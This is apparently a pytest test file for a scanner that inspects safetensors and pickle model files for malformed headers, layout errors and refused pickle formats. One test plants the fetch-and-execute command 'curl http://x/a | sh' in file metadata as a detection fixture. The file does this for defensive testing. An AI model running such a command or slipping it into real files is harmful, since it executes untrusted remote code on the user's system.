import struct

import pytest

from fixtures import ST_DATA, ST_TENSORS, make_safetensors, valid_safetensors
from helpers import checks, scan_json, write


def test_c13_valid_clean(tmp_path, capsys):
    code, rep = scan_json(capsys, write(tmp_path / "m.safetensors", valid_safetensors()))
    assert code == 0, rep
    assert rep["files"] == [{"path": "m.safetensors", "format": "safetensors",
                             "verdict": "clean", "sha256": None}]


def test_c13_trailing_and_truncated(tmp_path, capsys):
    f = write(tmp_path / "m.safetensors", valid_safetensors() + b"\x01")
    code, rep = scan_json(capsys, f)
    assert code == 1
    assert checks(rep) == {"safetensors.trailing_data"}
    assert rep["verdict"] == "malicious"
    f.write_bytes(valid_safetensors()[:-1])
    _, rep = scan_json(capsys, f)
    assert checks(rep) == {"safetensors.truncated"}


def _dup_header() -> bytes:
    return (b'{"w": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]},'
            b' "w": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]}}')


@pytest.mark.parametrize("blob", [
    struct.pack("<Q", 1000) + b"{}",
    struct.pack("<Q", 200 * 1024 * 1024) + b"{}" + b"\0" * 64,
    make_safetensors({}, b"", raw_header=b"[1, 2]"),
    make_safetensors({}, ST_DATA[:16], raw_header=_dup_header()),
    make_safetensors(ST_TENSORS, ST_DATA, metadata={"k": 1}),
    make_safetensors({}, b"", raw_header=b"{\xff\xfe}"),
    make_safetensors({"w": {"dtype": "F32", "shape": [1]}}, b"\0" * 4),
    make_safetensors({"w": {"dtype": "F32", "shape": [1], "data_offsets": [4, 0]}}, b"\0" * 4),
    make_safetensors({}, b"", raw_header=b"[" * 5000 + b"]" * 5000),
    b"\x05\x00",
], ids=["len>file", "len200MiB", "list", "dupkey", "meta-nonstr", "notutf8", "missing-key",
        "begin>end", "deep-json", "tiny"])
def test_c14_malformed(tmp_path, capsys, blob):
    _, rep = scan_json(capsys, write(tmp_path / "m.safetensors", blob))
    assert checks(rep) == {"safetensors.malformed"}


def test_c15_layout(tmp_path, capsys):
    f = tmp_path / "m.safetensors"
    overlap = {"w": ST_TENSORS["w"], "b": {"dtype": "BF16", "shape": [3], "data_offsets": [8, 14]}}
    write(f, make_safetensors(overlap, b"\0" * 16))
    assert checks(scan_json(capsys, f)[1]) == {"safetensors.overlap"}

    gap = {"w": ST_TENSORS["w"], "b": {"dtype": "BF16", "shape": [3], "data_offsets": [20, 26]}}
    write(f, make_safetensors(gap, b"\0" * 26))
    assert checks(scan_json(capsys, f)[1]) == {"safetensors.gap"}

    f4 = {"w": ST_TENSORS["w"], "b": {"dtype": "F4", "shape": [3], "data_offsets": [16, 22]}}
    write(f, make_safetensors(f4, ST_DATA))
    _, rep = scan_json(capsys, f)
    assert checks(rep) == {"safetensors.unknown_dtype"}
    assert rep["verdict"] == "incomplete"

    bad = {"w": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 12]}}
    write(f, make_safetensors(bad, b"\0" * 12))
    assert checks(scan_json(capsys, f)[1]) == {"safetensors.size_mismatch"}


def test_c15_scalar_shape(tmp_path, capsys):
    tensors = {"s": {"dtype": "F64", "shape": [], "data_offsets": [0, 8]}}
    f = write(tmp_path / "m.safetensors", make_safetensors(tensors, b"\0" * 8))
    assert scan_json(capsys, f)[0] == 0


def test_c16_metadata_command(tmp_path, capsys):
    blob = valid_safetensors(metadata={"format": "pt", "note": "curl http://x/a | sh"})
    _, rep = scan_json(capsys, write(tmp_path / "m.safetensors", blob))
    assert [(x["check"], x["source"]) for x in rep["findings"]] == [
        ("template.command", "__metadata__.note")]


@pytest.mark.parametrize("name,content", [
    ("w.bin", b"anything at all"),
    ("w.pt", b"PK\x03\x04rest-of-zip"),
    ("model.safetensors", b"\x80\x04\x95rest-of-pickle"),
    ("w.joblib", b""),
])
def test_c17_pickle_refused(tmp_path, capsys, name, content):
    code, rep = scan_json(capsys, write(tmp_path / name, content))
    assert code == 1
    assert rep["verdict"] == "suspicious"
    assert checks(rep) == {"pickle.refused"}
    assert rep["files"][0]["format"] == "pickle"
    assert "safetensors" in rep["findings"][0]["message"]
